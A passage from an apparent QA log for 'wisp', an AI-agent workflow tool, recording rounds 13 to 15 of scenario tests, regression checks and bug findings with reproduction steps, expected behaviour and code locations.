| 2 | Nightly run, following R12 #9's hint: `triggers: { rnight: { on: schedule, cron: "every day at 9", workflow: tiny } }` in the repo's `.wisp/`, `apply`, `automations trigger test`, `trigger fire` | **FAIL**: applies and fires, but the run's `project` is `""` and its agents ran in `~/.wisp/scratch/<id>`, not the repo; nothing said (finding 2) |
| 3 | Chain outputs: `${{ tasks.judge.output.score }}`, `${{ tasks.judge.output }}`, `.state`, `score > 5` in a prompt; an `if:`-skipped step and one that needs it | PASS: `score=7 all={"score":7,"text":"All done.","verdict":"APPROVE"} st=done gt=true`; the step after an `if:` skip runs (by design, `core/src/lib.rs` tests) |
| 4 | Inputs written as GitHub Actions does: `pr: { required: true, description: … }`, `n: { type: number, default: 3 }`, `tag: { default: v1 }`; run without `pr`, with `n=abc`, `12`, `--pr 12`, `PR=12` | **FAIL**: validate passes, the run starts without `pr`, the agent gets `pr={"description":"the PR number","required":true} … tag={"default":"v1"}`; `n=abc` accepted (finding 3). The slips `12`, `--pr 12`, `PR=12` PASS (named) |
| 5 | Fix and retry: `fix` fails at `b` (`agent=gpt5`); change `b`'s agent and retry it; or add `b2` and retry `c` | **GAP**: `--change` refused (`b has started`), `--retry b` reruns the same bad agent; `--add b2 --retry c` → `Done: … retrying c`, `ok true`, and `c` stays skipped (finding 4) |
| 6 | Rename `newwf` → `newer` in `.wisp/`, `plan`, `apply`, `apply --prune` | PASS: `1 no longer declared here: --prune removes them (workflow/newwf)`; prune removes it |
| 7 | Factory YAML slips: `promt`, `loop.then: retry`, empty stations, `check:` station, `agent: gpt5`, `checks: { run: "true" }`, `${{ inputs.x }}` in a station prompt | PASS for each but the last: **FAIL**, `${{ inputs.x }}` passes `validate` and reaches the agent literally (`Task: do it  FACB ${{ inputs.x }}`) (finding 6) |
| 8 | Lead agent over `/api/mcp`: `workflows_run` with an undeclared input, a name that isn't applied, an inline `spec` with slips, `notify: false` | PASS for the refusals. **FAIL**: with `notify: false` (stored `notify: false`) the answer still says `end your turn, and wisp sends you every step's result as a message when the run ends` (finding 5) |
| 9 | Export round trip: `wisp export workflow > exp.yml`, `wisp diff -f exp.yml` | PASS: `0 to add, 0 to change, 0 to remove, 6 unchanged` |
| 10 | Watch by name: `workflows status long`, `wait long`, `stop long` while a `long` run goes | **GAP**: `no workflow run long (no task long)` exit 4; `wait long` / `stop long` print bare usage, exit 2 (finding 7) |
| 11 | Edit and re-apply while a run goes: change `long.b`'s prompt, `apply` mid-run, release the gate | PASS: the running run keeps the prompt it started with (`LONGB`) |
| 12 | Output schema with retries: `retries: 1`, `required: [summary]` the agent never gives, `optional: true` next step | PASS: two tries, `✗ a  its output needs summary (it gave {…})`, exit 1 |

### Status (fix/wf-r14)

| Finding | Status |
|---|---|
| 1 a step whose agent never started says "it ended error" (R12 #1) | fixed: its answer's summary is said (`it ended error: no harness gpt5`), verified |
| 3 inputs written as declarations (`{ required: true }`, `{ type, default }`) | fixed: read as declarations, required ones asked for, `type` checked |
| 5 `notify: false` still promised a message | fixed |
| 7 `workflows status <workflow name>` | fixed: says it's a name and how to find its runs |
| 8 the rerun refusal said `wisp run <name>` | fixed: names the workflow |
| 2, 4, 6, rest of 7 and 8 | open |

### Findings (round 13)

1. **bug (regression of R11 #8 / R12 #1, third round), med**: a step whose agent never started still says only
   `it ended error`.
   - `f13/pick.yml` (`a: { agent: "${{ inputs.agent }}" }`): `x run pick --formula f13/pick.yml agent=gpt5 --wait` →
     `✗ a  it ended error`, exit 1. `workflows status <run> --json`: step `why: "it ended error"`, while its
     `said`/`out` hold `no harness gpt5`.
   - Expected: `✗ a  no harness gpt5` (and the same `why`). Code: `outcome` (`plugins/workflows/host/src/run.rs:466`)
     reads only the last turn's text; a task that never started has no turn (`last` is None, the unit test at
     `host/src/lib.rs:477` pins `"it ended error"`). The reason is on the task's own output (`out.summary`), which
     `look` already has.
2. **bug, med**: a trigger declared in a repo's `.wisp/wisp.yml` runs its workflow in a scratch folder, not the repo.
   - Following R12 #9's hint: `triggers: { rnight: { on: schedule, cron: "every day at 9", workflow: tiny } }` in
     `/tmp/wf13/repo/.wisp/wisp.yml`, `x apply --yes`, `w automations trigger fire rnight` → the run's
     `project: ""`, its agents' cwd `/tmp/wf13/home/.wisp/scratch/01a2320cbb84…`. The plan said only `runs the workflow
     tiny by itself on schedule (rnight)`.
   - Expected: a trigger from a folder's `.wisp/` runs in that folder (as `wisp run` does), or the plan warns `runs in a
     scratch folder: add project: /tmp/wf13/repo`, and the `on:` hint includes `project:`. Code: `TriggerSpec.project`
     (`plugins/automations/api/src/spec.rs:39`), the `workflows.run` call in `plugins/automations/host/src/engine.rs:884`.
3. **bug, med**: an input declared as an object (`{ required: true }`, `{ type: number, default: 3 }`, `{ default: v1 }`)
   is taken as its default value.
   - `f13/inp.yml`: `validate` ✓; `x run inp --formula f13/inp.yml --wait` (no `pr`) runs, the agent gets
     `INP pr={"description":"the PR number","required":true} n={"default":3,"type":"number"} tag={"default":"v1"}`;
     `n=abc` accepted. (`pr: ~` is required: `req needs pr=…`.)
   - Expected: read `default`/`required`/`description`/`type` (the GitHub Actions shape users copy), or refuse at
     validate: `inputs.pr: a value is its default; a required input is pr: ~`. Code: `WorkflowSpec.inputs:
     BTreeMap<String, Value>` (`plugins/workflows/api/src/lib.rs:110`) and the input check in `workflows/core`.
4. **UX gap + bug, med**: a failed step can't be retried with a fix, and a retry that can't run says it did.
   - `f13/fix.yml`, `run fix … agent=gpt5 --wait` → `✗ b`, `– c`. `workflows edit $R --retry b --change
     '{"b":{"agent":"claude"}}'` → `b has started: only a step that hasn't can change`; `--retry b` alone reruns gpt5
     (fails again). `--add '{"b2":{…,"needs":["a"]}}' --retry c` → `ok true`, `said Done: added b2; retrying c`, and
     `wait` shows `– c  a task it needs failed`.
   - Expected: `--retry X --change '{X:{…}}'` changes a failed step before its retry; a retry whose step still can't
     start is refused (`c needs b, which failed: retry b`). Code: `workflows.edit` (`plugins/workflows/host/src/edit.rs`,
     the change-only-unstarted rule) and `core/src/edit.rs`.
5. **bug, med**: `workflows_run` with `notify: false` tells the agent it will be sent the result.
   - Lead agent `/api/mcp`: `workflows_run {name: tiny, inputs: {who: bob}, notify: false}` → `said: "… Don't do its
     steps yourself: end your turn, and wisp sends you every step's result as a message when the run ends. …"`;
     `workflows status` shows `notify: false`. An agent following it ends its turn and is never told.
   - Expected: with `notify: false`, say to follow it with `workflows_status` (no promise of a message). Code: the
     `said` text in `plugins/workflows/host/src/run.rs:905-912` ignores the run's `notify`.
6. **bug, low**: `${{ … }}` in a factory station prompt passes validate and reaches the agent literally.
   - `f13/fac2.yml` (`build: { prompt: "FACB ${{ inputs.x }}" }`): `validate -f` ✓; `wisp run "do it" --factory f4
     --formula f13/fac2.yml --wait` → the agent got `Task: do it  FACB ${{ inputs.x }}`.
   - Expected: validate says `factories.f4.stations.build.prompt: a factory takes no ${{ }} (it builds the task's
     prompt)`. Code: the factory kind's checks (`plugins/factory`).
7. **UX gap, low**: a workflow's name where wisp wants something else isn't led anywhere.
   - `newwf` added to `.wisp/wisp.yml`, not applied: `x run newwf --wait` → `no declared task, recipe or workflow named
     newwf` + usage, exit 2 (nothing says `.wisp/wisp.yml declares it: wisp apply, or --formula .wisp/wisp.yml`);
     `run tinyy` → the same, no `tiny?`; exit 2 where `workflows status nosuch` gives 4. While `long` runs:
     `workflows status long` → `no workflow run long (no task long)`; `wait long`, `stop long` → bare usage, exit 2.
   - Expected: say it's declared but not applied; offer the close name; for a workflow name where a run is wanted, its
     newest run (or `long is a workflow: wisp ls --workflow long`). Code: `run_miss` (`crates/wisp/src/words.rs:1137`),
     `main.rs:224`, `tasks_cli.rs:868`.
8. **bug (rest of R12 #3), low**: `wisp rerun <run> who=bob` prints the bare `wisp rerun` usage (exit 2) instead of the
   refusal R12 #3 asked for (`a run reruns as it ran: wisp run tiny who=bob`); the `--from`/`--formula` refusal says
   `wisp run <name> [k=v…]` though the run's workflow (`tiny`) is known. Code: `rerun_workflow`
   (`crates/wisp/src/tasks_cli.rs`).

## Round 14 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at 85ee49a8, copied to `/tmp/wf14/bin/wisp`, port 4966, `HOME=/tmp/wf14/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent`, `WISP_GH_BIN` is `wisp-fake-gh`; `FAKE_CREW_BLOCK_FILE` gives every
answer `{"type":"output","value":{"verdict":"APPROVE","score":7}}`; `FAKE_GATE=/tmp/wf14/gate`. Repo `/tmp/wf14/repo`
(round 13's `.wisp/wisp.yml`, applied), formulas in `/tmp/wf14/f14/*.yml`. The user's MCP is `wisp mcp` (`/tmp/wf14/mcp.py`);
the lead agent's calls go to `/api/mcp` with a gated task's headers (`/tmp/wf14/hmcp.py`). `x` = the wrapper plus `[exit=N]`.

### Regression check

| Earlier finding | Now |
|---|---|
| R13 #1 a step whose agent never started says "it ended error" | holds: `run pick --formula f14/pick.yml agent=gpt5 --wait` → `✗ a  it ended error: no harness gpt5`; `--json` `why` the same |
| R13 #3 inputs as declarations | holds for `{ required: true, description }`, `{ type: number, default: 3 }`, `{ default: v1 }`: `gin needs pr=…`; `n=abc` → `input n is a number, not "abc"`; the agent got `pr=12 n=3 tag=v1`. But see findings 3 and 4 (`required: false`, `options:`) |
| R13 #5 `notify: false` promised a message | holds: `… you asked not to be told when it ends, so read it with workflows_status …` |
| R13 #7 `workflows status <workflow name>` | holds: `tiny is a workflow's name; its runs are tasks (wisp ls --workflow tiny)`, exit 4 |
| R13 #8 the rerun refusal names the workflow | holds: `… for the workflow as it is now, wisp run tiny [k=v…]` |
| R12 #10 `wisp run "<prompt>"` | **FAIL** (only holds with `--wait`): `run "add a pow function"`, `… -d`, `… --mode plan`, `… --json`, `… --agent codex` → the agent got `run add a pow function` (finding 1) |
| R12 #5, #6, #7, #8; R11 #2, #4; R10/R9 factory `--wait`; R3 #3; R5 #11 | hold (`tasks.a.prompt: a ${{ without its }}`; the `output:` shorthand refused with an example; MCP `wisp_wait` on a run lists its steps; `stop` then `wait` → `✗ a stopped`, `stopped`, exit 1; `run "…" --factory gfac --wait --timeout 4` → 124; `--timeout abc` → 2; `workflows status nosuch` → 4; `run tiny --agent codex` refused) |

Still open and seen again (not re-reported): R8 #4 (`wisp run tiny` after editing `.wisp/` without `apply` silently runs
the applied prompt), R10 #5 (`workflows list` shows names only), R12 #4 (`show <step>` → `(output: update wisp to see this)`),
R13 #8 rest (`rerun <run> who=bob` → bare usage), R6 #5b (a step `on:` another machine runs here), R4 #10 (`timeout:` has
no unit: `timeout: 30s` → `should be integer or null`, nothing says minutes while the CLI's `--timeout` is seconds).

### Scenarios

| # | Scenario (persona: goal → steps → expected) | Result |
|---|---|---|
| 1 | `needs:` slips: `needs: [aa]`, a cycle, `needs: a`, `depends_on:`, a list of steps, `timeout: 30s`, `${{ env.HOME }}`/`${{ secrets.TOKEN }}`, `${{ steps.a.output.text }}` → each refused with the field | PASS (each named; `needs: a` and the list form are refused, not read as GitHub Actions does) |
| 2 | Compare agents: `matrix: { agent: [claude, codex] }`, then `sum` reading `${{ tasks.m.output.text }}` (CLI, and a lead agent's inline spec) | **FAIL**: validate passes, `sum` got `MXSUM … \|  \| …`: the field reads empty (finding 5) |
| 3 | Release inputs as GitHub Actions writes them: `env: { type: choice, options: [staging, prod], default: staging }`, `dry: { type: boolean, default: false }`, `note: { type: string, required: false }` | **FAIL**: `ch needs note=…` (an optional input is required, finding 3); without `note`, the agent got `env={"default":"staging","options":[…],"type":"choice"}` and `env=qa` passes (finding 4); `dry=yes` refused (PASS) |
| 4 | Pass a list and a multi-line text: `'files=["a.rs","b.rs"]'` to a `foreach` over an input, `"body=line one\nline two"`; `files=a.rs,b.rs` | PASS (two items, the newline arrives); `files=a.rs,b.rs` → `input files is a array, not "a.rs,b.rs"` (no hint to write a JSON list) |
| 5 | Script the result: `run en --wait --json` then read `.steps[].out.verdict`; `ls --workflow en [--json]` | PASS |
| 6 | Multi-turn step (`steps: [MT2, MT3]`), `concurrency: 1`, `title:`/`phase:` | PASS: three turns in order, `c` got `a`'s text. GAP (minor): `--wait`/`wait` show `✓ a`, not the step's `title` or phases |
| 7 | Change and re-apply: edit `tiny.a`'s prompt → `plan`, `diff` | PASS: `tasks/a/prompt: "…" → "…"`, `0 to add, 1 to change` |
| 8 | Factory with failing checks from a formula: `fc` (`checks: { run: ["…; exit 3"] }`, `loop: { max: 2, then: stop }`), `wisp run "make the thing" --factory fc --formula f14/fc.yml --wait` | **FAIL**: returns at once, `[review]`, exit 0; the factory then ends failed (`Checks still fail after 2 rounds`). Applied and run without `--formula`: `[error]`, exit 1 (finding 2) |
| 9 | Lead agent over `/api/mcp`: inline `spec` with a matrix, end the turn, get told | PASS: the next turn got `the workflow agentmx ended done (3 of 3 …)` with each step's task; the matrix-field slip passes there too (finding 5) |
| 10 | Clean-up on failure: `cleanup: { needs: [a], if: "${{ tasks.a.state == 'failed' }}" }` with `a` failing | **GAP**: `– cleanup  a task it needs failed`; with `a: optional: true` cleanup runs but the run ends `done`, exit 0 (finding 8) |
| 11 | Formula slips a run doesn't catch: `agent: gpt5x`, `on: buildbox`, `project: ../other`, `project: /nosuch` via `run --formula` | **FAIL**: `validate -f` refuses `gpt5x` and `buildbox`; `run --formula` runs both (`buildbox`'s step ran here, `done`, exit 0) (finding 7). Relative and missing `project:` PASS |
| 12 | Inputs in other step fields: `title: "Review PR ${{ inputs.pr }}"`, `project: "${{ inputs.dir }}"`, `mode: "${{ inputs.m }}"`, `steps: ["… ${{ inputs.pr }}"]` | `mode`, `steps` PASS (filled: `plan` → `--disallowedTools Edit`). **FAIL**: `title` stays literal in `ls`/`status`; `project` → `✗ b  Not a project folder: ${{ inputs.dir }}`; both pass validate (finding 6) |
| 13 | Stop a run that already ended: `wisp stop <failed run>`, `<done run>`, `<done step>` | **GAP**: `✓ stopped`, exit 0 each time, nothing changed; `workflows stop` on the same run → `no workflow run … is going`, exit 4 (finding 9) |
| 14 | Same workflow declared in two `.wisp/` files | PASS: `workflow.tiny is declared twice: extra.wisp.yml:3 and wisp.yml:18` |

### Status (fix/wf-r15)

| Finding | Status |
|---|---|
| 1 `wisp run "<prompt>"` sends "run <prompt>" (R12 #10 regression) | fixed on the plain launch path too (`run the tests` keeps its words), verified |
| 2 `--factory --formula --wait` returns at once | fixed: `wait_shown` waits for a factory |
| 3 `required: false` with no default treated as required | fixed: optional, empty |
| 4 `type: choice` with `options` | fixed: read as a declaration, values checked against its options |
| 5 a field of a matrix/foreach step's output | fixed: validate says it's the list of runs and how to read one |
| 6 `${{ }}` in `title:` / `project:` | fixed: filled in and checked |
| 7 `run --formula` skips agent/machine checks | fixed: the formula's plan problems for the workflow refuse the run |
| 9 `wisp stop` on an ended task says "✓ stopped" | fixed: "nothing to stop" |
| 8 | open (a clean-up step that keeps the run failed) |

### Findings (round 14)

1. **bug (regression of R12 #10), med**: `wisp run "<prompt>"` still sends `run <prompt>` unless `--wait` is given.
   - `x run "add a pow function"` (also with `-d`, `--mode plan`, `--json`, `--agent codex`) → `◌ launched: run add a pow
     function`; the agent's stdin ends `run add a pow function`; `show` titles it `run add a pow function`. With `--wait`
     the agent gets `add a pow function`.
   - Expected: one quoted argument is the prompt on every path. Code: the `[one] if one.contains(char::is_whitespace)`
     rule is in `recipe_run` (`crates/wisp/src/commands.rs:375`); the no-`--wait` launch reaches the agent another way
     (the out line is the same, so check how `args` arrive there; the quoting is lost before `recipe_run` or the launch
     goes through a different route).
2. **bug, med**: `wisp run "<prompt>" --factory F --formula FILE --wait` returns at once, exit 0, while the factory runs.
   - `f14/fc.yml` (checks that exit 3, `loop: { max: 2, then: stop }`): `x run "make the thing" --factory fc --formula
     f14/fc.yml --wait --timeout 80` → `◌ started <id> under …`, `◌ make the thing [review]`, exit 0 (2 of 2). `show <id>`
     a moment later: `[error]`, `▦ fc: ✓ build · ✗ checks · Checks still fail after 2 rounds`. The same factory applied,
     without `--formula`: `[error]`, exit 1.
   - Expected: wait for the factory as the other launch paths do (R9 #9 / R10 #1). Code: `crates/wisp/src/tasks_cli.rs:446`
     calls `crate::scripted::wait_shown`; the plain path uses `sc::wait_factory` when `--factory` is given
     (`crates/wisp/src/commands.rs:388`).
3. **bug, med**: an input declared `required: false` (no default) is required.
   - `f14/opt.yml` `inputs: { note: { required: false, description: "optional note" } }`: `x run opt --formula … --wait`
     → `✗ opt needs note=…`, exit 1. Over `wisp mcp`, `workflows_run` with an inline spec → `wisp: specopt needs note=…`
     (CLI wording to an MCP caller). `note=` (empty) runs.
   - Expected: `required: false` runs with the input empty (null), as GitHub Actions does. Code: `input_default`
     (`plugins/workflows/core/src/lib.rs:911`) gives `Null` for a declaration without `default`, and Null means required.
4. **bug, med**: a declaration with any other key (`options:` for `type: choice`) is a plain default object.
   - `f14/ch.yml` `env: { type: choice, options: [staging, prod], default: staging }`: validate passes; the agent got
     `CH env={"default":"staging","options":["staging","prod"],"type":"choice"}`; `env=qa` is accepted.
   - Expected: read `options` (check the value is one; `type: choice` as GitHub Actions has it), or refuse an unknown key
     at validate (`inputs.env.options: …`). Code: `is_declaration` (`plugins/workflows/core/src/lib.rs:924`) accepts only
     `required|default|description|type`, so one more key makes the whole map a literal default.
5. **UX gap, med**: a named field of a matrix or foreach step's output reads empty, and validate passes it.
   - `f14/mx.yml`: `sum` reads `${{ tasks.m.output.text }}` from `m` (`matrix: { agent: [claude, codex] }`) → validate
     `✓`, the agent got an empty string there (`${{ tasks.m.output[1].output.text }}` works). The same in a lead agent's
     inline `spec`, and for `.length`, `.verdict` and a foreach step (`f14/mx2.yml` validates). R8 #5's fix (`its schema
     says …`) skips these steps.
   - Expected: `tasks.sum: m is a matrix step: its output is a list of runs (tasks.m.output[0].output.text)`. Code:
     `undeclared` (`plugins/workflows/core/src/lib.rs:222`) returns `None` for matrix/foreach steps.
6. **bug, low–med**: `${{ … }}` in a step's `title:` or `project:` is never filled in, and validate passes it.
   - `f14/ti.yml`: `title: "Review PR ${{ inputs.pr }}"` → `ls` row `ti · Review PR ${{ inputs.pr }} · a`, `workflows
     status` title the same; `project: "${{ inputs.dir }}"` → `✗ b  Not a project folder: ${{ inputs.dir }} isn't a full
     path to a folder`, exit 1. (`mode`, `steps` are filled.)
   - Expected: fill `title` and `project` like `agent`/`mode`, or refuse `${{ }}` there at validate. Code: `fill_fields`
     (`plugins/workflows/core/src/lib.rs:583`) covers agent, model, effort, mode, on; `check`'s field list (line 84) too.
7. **bug, med**: `wisp run <wf> --formula F` skips the checks `validate -f F` runs on agents and machines.
   - `f14/onf.yml` (`agent: gpt5x`): `validate -f` → `no agent named gpt5x: …`, exit 1; `run onf --formula … --wait` runs
     it (`✗ a  it ended error: no harness gpt5x`). `f14/onm.yml` (`on: buildbox`, no such machine): `validate -f` →
     `no machine named buildbox`; `run onm --formula … --wait` → `✓ a`, `a runs on this computer: …`, `done`, exit 0: a
     step pinned to another machine ran here and passed.
   - Expected: refuse before starting with the same lines validate prints (R1 #7 asked this for `--spec`). Code:
     `workflows.run` checks only `core::check` (`plugins/workflows/host/src/run.rs:802`); the reference checks live in the
     resources plan (`plugins/resources/core/src/overlay.rs`, `named_nothing`).
8. **missing feature, med**: no clean-up/notify step for a failed step without hiding the failure.
   - `f14/onf.yml`: `cleanup: { needs: [a], if: "${{ tasks.a.state == 'failed' }}" }` → `– cleanup  a task it needs
     failed`, the `if:` never read; validate accepts an `if:` that can't be true. With `a: optional: true` the cleanup
     runs, but the run ends `done`, exit 0, so CI can't see `a` failed.
   - Expected: a way to run after a failed need and keep the run failed (GitHub's `if: failure()` / `always()`, e.g. an
     `if:` that reads a need's `state` is evaluated even when it failed), or validate says `tasks.cleanup.if reads
     tasks.a.state == 'failed', which a required a never reaches: make a optional`. Code: the skip-on-failed-need rule in
     `plugins/workflows/core/src/lib.rs` (`next`), before `if` is evaluated.
9. **UX gap, low**: `wisp stop <task that already ended>` says `✓ stopped`, exit 0.
   - `x stop <failed run>`, `x stop <done run>`, `x stop <done step>` → `✓ stopped`, exit 0, state unchanged (`failed`,
     `done`). `x workflows stop <failed run>` → `no workflow run … is going`, exit 4.
   - Expected: `… already ended (failed): nothing to stop`, with a non-zero exit like `workflows stop` (or exit 0 but
     saying so). Code: the `stop` command in `crates/wisp/src/tasks_cli.rs`.

## Round 15 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at bfaab88d, copied to `/tmp/wf15/bin/wisp`, port 4965, `HOME=/tmp/wf15/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent`, `WISP_GH_BIN` is `wisp-fake-gh`; `FAKE_CREW_BLOCK_FILE=/tmp/wf15/block.json`
(rewritten before each run to give the output under test), `FAKE_GATE=/tmp/wf15/gate`. Repo `/tmp/wf15/repo` (round 14's
`.wisp/wisp.yml` plus `rr`, applied), formulas in `/tmp/wf15/f15/*.yml`. The user's MCP is `wisp mcp` (`/tmp/wf15/mcp.py`);
the lead agent's calls go to `/api/mcp` with a gated task's headers (`/tmp/wf15/hmcp.py`). `x` = the wrapper plus `[exit=N]`.

### Regression check

| Earlier finding | Now |
|---|---|
| R14 #1 `wisp run "<prompt>"` sends `run <prompt>` | holds for `run "…"`, `-d`, `--mode plan --json`, `--wait`, `--wait --json`. **FAIL** with a flag that takes a value: `run "zq13 two words" --wait --timeout 30` and `run "zq22 two words" --factory fc --wait` → the agent got `run zq13 two words` (finding 1) |
| R14 #2 `--factory --formula --wait` | holds: waits, `[error]`, `Checks still fail after 2 rounds`, exit 1 |
| R14 #3 `required: false` | holds: `OPT note=`, done |
| R14 #4 `type: choice` + `options` | holds: `env=qa` → `input env is one of staging, prod, not "qa"`, exit 1 (but see finding 6 for a default outside them) |
| R14 #5 matrix/foreach output field | holds: validate names the list and how to read one |
| R14 #6 `${{ }}` in `title:`/`project:` | holds: `ti · Review PR 1 · a`; `b` ran in `/tmp/wf15/other` |
| R14 #7 `run --formula` skips agent/machine checks | holds: `onf can't run: … no agent named gpt5x`, `onm can't run: … no machine named buildbox`, exit 1 |
| R14 #9 `stop` on an ended task | holds: `nothing to stop: … isn't running (review)` |
| Spot checks R3 #3, R12 #3, R12 #8, R13 #3, R13 #7, R13 #8 | hold (`--timeout 2` → 124; `rerun <run> --from latest`/`--formula` refused with `wisp run ch [k=v…]`; `stop` then `wait` → `✗ a stopped`, exit 1; `gin needs pr=…`, `n=abc` refused; `workflows status tiny` → name hint, exit 4) |

Still open and seen again (not re-reported): R3 #7 (`wisp show <run>` has no steps), R8 #7 (no functions: no
`.length`/`contains`, so a fan-out can't be counted), R9 #9 (duplicate key says `set DuplicateKeyPolicy in Options`), R13 #4
(`--change` on a failed step: `b has started`), rest of R13 #8 (`rerun <run> who=bob` → bare usage), R2 #13's `factory:` step
and R5 #8's `run:` step (both refused as unknown fields). R14 #8 not re-tested.

### Scenarios

| # | Scenario (persona → steps) | Result |
|---|---|---|
| 1 | CI script author: `wisp run "<prompt>" --wait --timeout 30`, `--factory fc --wait`, `--wait --json`, `--factory fc` | **FAIL**: the two with a valued flag send `run <prompt>` (finding 1) |
| 2 | YAML slips: duplicate step key, a tab, bare `if: "tasks.a.output.ok"`, `if: ${{ inputs.dry == 'true' }}` on a boolean | PASS (each refused with its line, or evaluated as GitHub does) |
| 3 | Input declarations with mistakes: `default: qa` outside `options`, `type: number, default: "three"`, `type: choice` with no options, `pr-number` | **FAIL**: validate passes all three slips; the run uses `qa` and `three` (finding 6). `pr-number` PASS |
| 4 | Nested output: `plan` gives `{ meta: { count }, files: [{ path, risk }] }`, `foreach` over `files` reading `item.path`, `sum` reading `meta.count` | **FAIL**: nested `required` unchecked (`meta` without `count`, a file without `path` → done, empty prompts); typos `meta.langg`, `item.owner` pass validate (finding 2) |
| 5 | Empty fan-out: `plan` gives `files: []`; `after` reads `${{ tasks.each.output }}`; `foreach` over a `type: string` input | **FAIL**: `after` got one phantom run `[{"matrix":{},"output":null,"state":"skipped"}]` (finding 5). The string input: `gave a text, not a list` at run time, PASS |
| 6 | Fix and retry: `rr` fails at `b` (output lacks `ok`), fix the agent's answer, `workflows edit <run> --retry b`, then with `--change` | PASS: only `b`, `c` ran again (`a` once). `--change` still refused (R13 #4). **GAP**: the step id `ls` shows first → `no workflow run …` (finding 7) |
| 7 | Compare agents × effort: `matrix: { agent: [claude, codex], effort: [low, high], exclude: [{ agent: codex, effort: high }] }`; agents from an input | **FAIL**: `exclude` is a third dimension, codex/high ran (finding 3). `matrix.agent: "${{ inputs.agents }}"` refused (two lines, one serde's); `foreach` over the input with `agent: ${{ item }}` works |
| 8 | Lead agent over `/api/mcp`: inline `spec` with `inputs`, `plan` (output `files`), `foreach` review (output `verdict`), `sum`; `workflows_status`; end the turn | **FAIL**: runs in the lead's worktree, status has every `out`, but the message the lead gets has only `All done.` per step, no `files`/`verdict` (finding 4) |
| 9 | User in their harness over `wisp mcp`: `workflows_run rr`, `wisp_wait` (30 s), `wisp_get` | **GAP**: `- b [done] All done.`: `b`'s `{ ok: true }` isn't there (finding 4) |
| 10 | Long step: `timeout: 0.1` → `timeout: 1, retries: 1` with a gated step, `workflows status` meanwhile | PASS: refused as not whole minutes; `try 1 failed: it ran past its timeout`, then `✗ slow it ran past its timeout`, exit 1. **GAP**: status says `held true` the whole time (finding 7) |
| 11 | Triage from an issue file: `run body issue=@issue.txt --wait` | **GAP**: the agent got `BODY: @issue.txt` (finding 8) |
| 12 | GitHub Actions habits: `with:`, `steps: [- run: …]`, `github.event.inputs.pr`, `env.X`, `tasks.a.outputs.n`, `type: int`, `needs: a`, a step with no prompt | PASS: each refused with the field and what it takes |
| 13 | Conditional deploy: `deploy` (`if: inputs.deploy`, false) → `smoke` needs it | PASS by design (R13: an `if:` skip lets later steps run) |

### Status (fix/wf-r16)

| Finding | Status |
|---|---|
| 1 `run "<prompt>"` with `--wait --timeout N` / `--factory F` (R14 #1 regression) | fixed: a flag's value is no word; verified |
| 2 nested output schemas unchecked | fixed: nested required/types checked (`meta.count`, `files[0].path`), nested undeclared fields said by validate |
| 3 matrix `exclude:` read as a dimension | fixed: the combinations it lists are left out |
| 4 structured outputs missing from the lead's message and `wisp_wait` | fixed: a step's fields are said beside its text |
| 5 a foreach with no items gave one fake run | fixed: `[]` |
| 6 input declarations not checked | fixed: options, default in options, default's type |
| 8 `issue=@file` | fixed: the file's text |
| 7 | open (status wording: `held`, a step's id, failed-schema steps in `ls`) |

### Findings (round 15)

1. **bug (regression of R12 #10 / R14 #1), med**: `wisp run "<prompt>"` with `--wait` plus a flag that takes a value
   sends `run <prompt>`.
   - `x run "zq13 two words" --wait --timeout 30` → `◌ run zq13 two words [review]`; the agent's stdin is `run zq13 two
     words`. Same for `--timeout 30 --wait`, `--wait --json --timeout 50`, `--factory fc --wait` (applied factory: `◌
     run zq22 two words [error]`, the factory's prompt `run zq22 two words`). Without a valued flag (`--wait`, `--wait
     --json`, `-d`, no flags) the prompt is right.
   - Expected: one quoted argument is the prompt whatever flags follow. Code: `recipe_run`
     (`crates/wisp/src/commands.rs:377`) builds `typed` from `p.argv` dropping only the words that start with `-`, so a
     flag's value (`30`, `fc`) stays and `[one]` no longer matches. Use the parsed words (or skip each valued flag's
     value), and test it with `--timeout N`, `--factory F`, `--agent A`.
2. **bug, med**: an output schema's nested parts are never checked, and validate passes reads of fields they don't declare.
   - `f15/nest.yml`: `meta: { type: object, required: [count], … }`, `files: { type: array, items: { type: object,
     required: [path], … } }`. The answer `{"meta":{"lang":"js"},"files":[{"risk":"low"}]}` → `✓ plan`, done; `each` got
     `NESTEACH  risk=low`, `sum` got `count= … first=`. Validate passes `${{ tasks.plan.output.meta.langg }}` and
     `${{ item.owner }}` (neither declared); both read empty.
   - Expected: `its output needs meta.count` / `files[0].path` (and nested types/enums) as for top-level fields; validate
     says `meta has no langg (count, lang)`, `item has no owner (path, risk)` when the list's `items` declares
     properties. Code: `missing_output` (`plugins/workflows/core/src/lib.rs:839`) walks only top-level `properties`;
     `undeclared` (line 216) checks only the first field.
3. **bug, med**: a matrix's `exclude:` is read as one more dimension; the excluded combination runs.
   - `f15/mx2d.yml`: `matrix: { agent: [claude, codex], effort: [low, high], exclude: [{ agent: codex, effort: high }] }`
     → validate `✓`; the run made 4 steps, each labelled `m[agent=…,effort=…,exclude={"agent":"codex","effort":"high"}]`,
     and `MX2D codex/high` ran.
   - Expected: `exclude` (and `include`) as GitHub Actions has them, or validate refuses them (`matrix.exclude isn't
     supported: …`). Also `matrix: { agent: "${{ inputs.agents }}" }` prints `should be array` plus serde's `invalid type:
     string …, expected a sequence`; it could say a list from an input is a `foreach` (which works). Code: `expand`
     (`plugins/workflows/core/src/lib.rs:285`) and the matrix check in `check`.
4. **bug, med**: structured step outputs never reach the agent that ran the workflow, nor `wisp_wait`/`wisp_get`.
   - Lead over `/api/mcp`: `workflows_run` spec `leadrev` (`plan` output `files`, `rev` output `verdict`); the message it
     got when the run ended: `- plan [done] (task …): All done.` / `- rev[1] [done] …: All done.`, no `files`, no
     `verdict`, while `workflows_status` has `out: {"files":["src/math.js"],…,"text":"All done."}`. Over `wisp mcp`,
     `wisp_wait`/`wisp_get` on `rr` → `- b [done] All done.` (b's `{ ok: true }` missing). The tool's description says
     "the task is told when the run ends (each step's state and output)".
   - Expected: each step's fields (without `text`) in the message and in `wisp_wait`'s lines. Code: `ended_message`
     (`plugins/workflows/host/src/run.rs:506`) prints JSON only for an object without `text`, but every object output has
     `text` since R4 #9, so it always prints the text line. The same in the `wisp_wait` run summary.
5. **bug, low–med**: a fan-out with no items gives the next step one phantom run.
   - `f15/fe0.yml`, `plan` gives `files: []`: `– each foreach: … gave no items`, then `after` got `FE0AFTER
